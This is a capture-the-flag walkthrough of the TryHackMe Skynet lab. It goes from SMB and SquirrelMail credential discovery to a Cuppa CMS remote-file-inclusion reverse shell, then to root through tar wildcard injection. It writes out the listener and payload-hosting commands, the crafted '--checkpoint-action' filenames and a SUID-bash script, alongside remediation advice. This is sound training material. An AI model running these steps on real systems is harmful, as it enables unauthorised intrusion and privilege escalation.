# Skynet — TryHackMe Walkthrough

A walkthrough of the **Skynet** room on TryHackMe, covering network reconnaissance, anonymous SMB enumeration, credential discovery through SquirrelMail, and exploitation of a vulnerable Cuppa CMS installation. Anonymous access to the SMB share reveals internal notes and log files. These provide a username and password clues that are used to access the SquirrelMail interface and recover the updated SMB credentials. Access to the `milesdyson` share then reveals a hidden web directory, where a Cuppa CMS administrator portal is discovered.

The Cuppa CMS installation is abused through a remote file inclusion path to execute a PHP reverse shell hosted by the attacker, resulting in initial access as `www-data`. Local enumeration reveals a root cron job that runs a backup script from `/var/www/html`. Because the backup script invokes `tar` with a wildcard, crafted filenames are interpreted as `tar` options. This cron wildcard injection is used to execute a script as root and create a SUID copy of Bash, enabling a privileged shell.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, and flags are lab-specific. Recovered secrets and flag values are intentionally omitted from this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Skynet |
| Difficulty | Easy |
| Operating System | Linux — Ubuntu (service and shell evidence) |
| Machine Type | Boot2Root |
| Primary Services | SSH, HTTP, SMB, POP3 |
| Web Applications | SquirrelMail, Cuppa CMS |
| Initial Information Disclosure | Anonymous SMB share |
| Credential Discovery | SMB notes/logs and SquirrelMail inbox |
| Initial Access | Cuppa CMS remote file inclusion / PHP reverse shell |
| Initial User | `www-data` |
| Privilege Escalation | Cron wildcard injection through `tar` |
| Final Access | Root |

## Scope

The assessment covers the exposed network services, anonymous SMB access, internal note and log files, the SquirrelMail login and mailbox, the `milesdyson` SMB share, web directory enumeration, the Cuppa CMS administrator portal, the remote file inclusion path used for initial access, and local privilege escalation through a root-owned backup cron job. Post-exploitation testing focuses on the backup script's use of a wildcard with `tar` and the resulting option-injection condition.

## Objectives

- Enumerate exposed ports and identify network services.
- Enumerate the SMB service using anonymous access.
- Retrieve and review `attention.txt` and the files in the `logs` directory.
- Identify the changed-credentials clue and username.
- Test the SquirrelMail email form using Burp Suite and inspect the mailbox.
- Recover the updated SMB credentials from the email.
- Authenticate to the SMB share as `milesdyson`.
- Locate `important.txt` and identify the hidden web directory.
- Enumerate the hidden directory and discover the Cuppa CMS administrator portal.
- Review the Cuppa CMS file-inclusion functionality.
- Host a PHP reverse shell and trigger it through the vulnerable include parameter.
- Obtain an initial shell as `www-data`.
- Retrieve the user flag.
- Inspect `/etc/crontab` and the root-owned backup script.
- Abuse the `tar` wildcard option-injection behavior.
- Obtain a root shell and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `SMBClient` · `SMB Enumeration` · `SquirrelMail` · `Burp Suite` · `Credential Discovery` · `Cuppa CMS` · `Remote File Inclusion` · `PHP` · `Python HTTP Server` · `Netcat` · `Linux Cron` · `tar` · `Wildcard Injection` · `SUID` · `Linux Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Anonymous SMB access
        |
        v
Read attention.txt and logs
        |
        v
Identify username and password-reset clue
        |
        v
Burp Suite testing of SquirrelMail email form
        |
        v
Recover updated SMB credentials from inbox
        |
        v
SMB access as milesdyson
        |
        v
Find important.txt and hidden web directory
        |
        v
Gobuster discovers Cuppa CMS administrator portal
        |
        v
Abuse remote file inclusion
        |
        v
PHP reverse shell as www-data
        |
        +----> user.txt
        |
        v
Inspect root cron job and backup.sh
        |
        v
tar wildcard option injection
        |
        v
Root-executed runme.sh creates SUID Bash
        |
        v
/tmp/bash -p
        |
        +----> root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The scan identifies the services exposed by the target, including the web server, SSH, and SMB-related services. The SMB service is especially interesting because anonymous access may disclose files or account information. HTTP is also a primary attack surface, while the mail service is relevant to the SquirrelMail workflow discovered later.

![Skynet walkthrough evidence 01](assets/skynet-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers the `/squirrelmail/` path, which hosts the webmail login interface. This becomes relevant when the SMB notes suggest that a password has been changed and that an email message contains updated access information.

![Skynet walkthrough evidence 02](assets/skynet-stage-02.png)

### 3. SMB Enumeration — Anonymous Access

Connect to the SMB service using the anonymous account:

```bash
smbclient -L //<TARGET_IP>/ -N
```

The report confirms that anonymous access is permitted. Connect to the available share:

```bash
smbclient //<TARGET_IP>/anonymous -N
```

Enumerate the share and inspect the available files:

```text
smb: \> ls
smb: \> cd logs
smb: \logs\> ls
```

The report identifies `attention.txt` and a `logs` directory containing log files. Download the relevant files for local inspection:

```text
smb: \> get attention.txt
smb: \logs\> get log1.txt
```

The note indicates that passwords have been changed and provides a username clue. The log file contains password-related information that helps guide the next stage.

![Skynet walkthrough evidence 03](assets/skynet-stage-03.png)

### 4. SquirrelMail — Email Form Testing

Navigate to the discovered SquirrelMail page and inspect its login and email functionality. The report uses Burp Suite to test the email form and identify an account whose mailbox can be accessed with the information gathered from SMB.

Use Burp Suite to capture the relevant request, review the response behavior, and test the candidate values in the authorized lab. The report's request results are shown below.

![Skynet walkthrough evidence 04](assets/skynet-stage-04.png)

After successful access, inspect the inbox for the password-reset message. The report finds an email with the subject **“Samba Password reset”**, containing the updated SMB password.

Do not publish the recovered password in the repository.

![Skynet walkthrough evidence 05](assets/skynet-stage-05.png)

### 5. SMB Enumeration — Access as `milesdyson`

Use the credentials recovered from the SquirrelMail inbox to authenticate to the SMB share as `milesdyson`:

```bash
smbclient //<TARGET_IP>/milesdyson -U milesdyson
```

Enumerate the share and inspect its contents:

```text
smb: \> ls
smb: \> get important.txt
```

The report identifies `important.txt` and a `notes` directory containing documentation files. The important note references a hidden web directory, which provides the next enumeration target.

![Skynet walkthrough evidence 06](assets/skynet-stage-06.png)

The contents of `important.txt` provide the hidden directory name used in the next step.

![Skynet walkthrough evidence 07](assets/skynet-stage-07.png)

### 6. Enumerate the Hidden Web Directory

Use Gobuster against the hidden directory identified in the SMB note:

```bash
gobuster dir -u http://<TARGET_IP>/<HIDDEN_DIRECTORY>/ \
  -w <WORDLIST_PATH>
```

The report discovers an `/administrator/` path inside the hidden directory. This leads to another login form and the Cuppa CMS administration interface.

![Skynet walkthrough evidence 08](assets/skynet-stage-08.png)

Open the discovered administrator page and confirm the Cuppa CMS login interface.

![Skynet walkthrough evidence 09](assets/skynet-stage-09.png)

### 7. Initial Access — Cuppa CMS File Inclusion

The report identifies a publicly documented file-inclusion vulnerability affecting the Cuppa CMS installation. The vulnerable administrator functionality accepts a URL parameter that can be modified to reference attacker-controlled content.

The report updates the existing link so that the first URL points to the target's vulnerable Cuppa CMS endpoint and the second URL references a PHP reverse-shell file hosted on the attacking machine. This causes the target to retrieve and include the remote PHP content.

Treat this as a remote file inclusion (RFI) issue: the application should not allow untrusted request parameters to select remote files for server-side inclusion.

The relevant configuration and modified link are visible in the original report screenshot.

![Skynet walkthrough evidence 10](assets/skynet-stage-10.png)

### 8. Host the PHP Payload and Start a Listener

Place the PHP reverse-shell file in a directory served by the attacking machine. Start a simple HTTP server from that directory:

```bash
python -m SimpleHTTPServer 80
```

For a modern Python installation, the equivalent command is:

```bash
python3 -m http.server 80
```

The report uses port `80` to serve the PHP file. The screenshot shows the target requesting `shell.php` from the attacker's HTTP server.

![Skynet walkthrough evidence 11](assets/skynet-stage-11.png)

In a separate terminal, start a Netcat listener on the callback port configured in the PHP payload:

```bash
nc -nvlp 1234
```

Keep both the HTTP server and listener running while triggering the vulnerable CMS link.

![Skynet walkthrough evidence 12](assets/skynet-stage-12.png)

### 9. Trigger the RFI and Obtain the Initial Shell

Open the modified Cuppa CMS URL in the browser. The vulnerable include functionality retrieves and executes the remote PHP payload. The report shows the URL being triggered through the administrator interface.

![Skynet walkthrough evidence 13](assets/skynet-stage-13.png)

When the callback arrives, verify the shell context:

```bash
whoami
id
```

The report confirms an initial shell as `www-data`.

![Skynet walkthrough evidence 14](assets/skynet-stage-14.png)

### 10. Retrieve the User Flag

After obtaining the initial shell, enumerate the accessible directories and locate the user flag:

```bash
find / -type f -name user.txt 2>/dev/null
```

Read the file from the location identified in the lab:

```bash
cat <PATH_TO_USER_FLAG>/user.txt
```

The report captures the user flag output. The flag value is intentionally omitted from this public write-up.

![Skynet walkthrough evidence 15](assets/skynet-stage-15.png)

### 11. Inspect Cron Jobs

The report identifies backup files and investigates scheduled tasks. Review the system crontab:

```bash
cat /etc/crontab
```

The output shows a root-owned scheduled task that runs the backup script:

```text
/var/milesdyson/backups/backup.sh
```

The task is scheduled to run periodically. Inspecting the script reveals that it changes to `/var/www/html` and invokes `tar` with a wildcard:

```bash
#!/bin/bash
cd /var/www/html
tar cf /home/milesdyson/backups/backup.tgz *
```

This is the critical privilege-escalation condition. Because the shell expands `*` into filenames and `tar` interprets arguments beginning with `--` as options, specially named files in the working directory can inject additional `tar` options.

![Skynet walkthrough evidence 16](assets/skynet-stage-16.png)

The backup script contents confirm the use of `tar` with the wildcard:

![Skynet walkthrough evidence 17](assets/skynet-stage-17.png)

### 12. Prepare the Root-Executed Script

The report creates a script named `runme.sh` in `/var/www/html`. The script copies Bash to `/tmp/bash` and sets the SUID bit on the copied binary:

```bash
cd /var/www/html

echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > runme.sh
chmod +x runme.sh
```

When the root-owned backup job processes the crafted `tar` arguments, the checkpoint action executes this script with root privileges.

![Skynet walkthrough evidence 18](assets/skynet-stage-18.png)

### 13. Create the `tar` Checkpoint Files

Create the specially named files in the same working directory used by the backup script:

```bash
cd /var/www/html

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh runme.sh'
```

These filenames are interpreted by GNU `tar` as checkpoint options when the wildcard is expanded by the backup script. The checkpoint action instructs `tar` to execute `runme.sh`.

Make sure the filenames and script are created in `/var/www/html`, because that is the directory the backup script changes into before running `tar`.

![Skynet walkthrough evidence 19](assets/skynet-stage-19.png)

Verify that the files exist:

```bash
ls -la
```

The report shows the checkpoint files and `runme.sh` in the web directory.

![Skynet walkthrough evidence 20](assets/skynet-stage-20.png)

### 14. Verify Root Access and Retrieve the Root Flag

Wait for the scheduled backup job to run. Once the root-owned task has executed the checkpoint action, the script creates `/tmp/bash` with the SUID bit set.

Execute Bash in privileged mode:

```bash
/tmp/bash -p
```

Verify the effective identity and retrieve the root flag:

```bash
whoami
id
cat /root/root.txt
```

The report confirms a root shell and displays the root flag.

![Skynet walkthrough evidence 21](assets/skynet-stage-21.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Anonymous SMB share exposes internal notes and logs | Medium | Discloses usernames, password-change clues, and information useful for further access |
| SquirrelMail account access exposes updated SMB credentials | High | Enables access to another SMB share and additional internal information |
| Cuppa CMS remote file inclusion | Critical | Allows attacker-controlled PHP content to be included and executed by the web server |
| Root cron job runs a backup script using `tar` with `*` | Critical | Allows filenames to be interpreted as command-line options |
| `tar` checkpoint action executes an attacker-controlled script | Critical | Provides command execution in the root cron context |
| SUID Bash created in `/tmp` | Critical | Allows a user to obtain a shell with elevated effective privileges |

## Remediation Recommendations

- Disable anonymous SMB access unless it is explicitly required.
- Restrict SMB share permissions and avoid storing credentials or sensitive operational notes in broadly accessible shares.
- Rotate credentials that have been exposed in notes, logs, or email messages.
- Enforce strong, unique passwords and multi-factor authentication for webmail and administrative accounts.
- Apply rate limiting and monitoring to authentication forms; do not rely on obscurity to protect login endpoints.
- Upgrade or remove vulnerable Cuppa CMS components.
- Never allow untrusted parameters to specify remote files for server-side inclusion. Use strict allowlists and safe local file identifiers.
- Store uploaded or remotely retrieved content outside executable web paths and disable script execution where it is not required.
- Avoid running root backup scripts with wildcard-expanded arguments in directories writable by unprivileged users.
- Use absolute, controlled file lists for backups and ensure the working directory and its contents are not writable by untrusted accounts.
- Use `--` where appropriate to terminate option parsing, and avoid passing attacker-controlled filenames to privileged utilities.
- Ensure backup scripts and their parent directories are owned by root and not writable by web-server accounts.
- Remove unexpected SUID binaries and monitor changes to SUID permissions, especially in world-writable directories such as `/tmp`.
- Review cron jobs regularly and run scheduled tasks with the minimum privileges required.

## References

- [TryHackMe — Skynet](https://tryhackme.com/room/skynet)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Samba Documentation](https://www.samba.org/samba/docs/)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [GNU tar Manual](https://www.gnu.org/software/tar/manual/)
- [GTFOBins](https://gtfobins.github.io/)

---

*All 21 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, Gobuster results, anonymous SMB enumeration, Burp Suite email-form testing, SquirrelMail password-reset email, authenticated SMB access and notes, important.txt hidden-directory clue, second Gobuster scan, Cuppa CMS login page, modified RFI link, Python HTTP server request, Netcat listener, browser-triggered RFI URL, initial www-data reverse shell, user flag, crontab, backup.sh, runme.sh creation, tar checkpoint file creation, directory verification, and final root shell/root flag. Commands are copyable; target addresses and sensitive lab credentials are replaced with placeholders or omitted.*
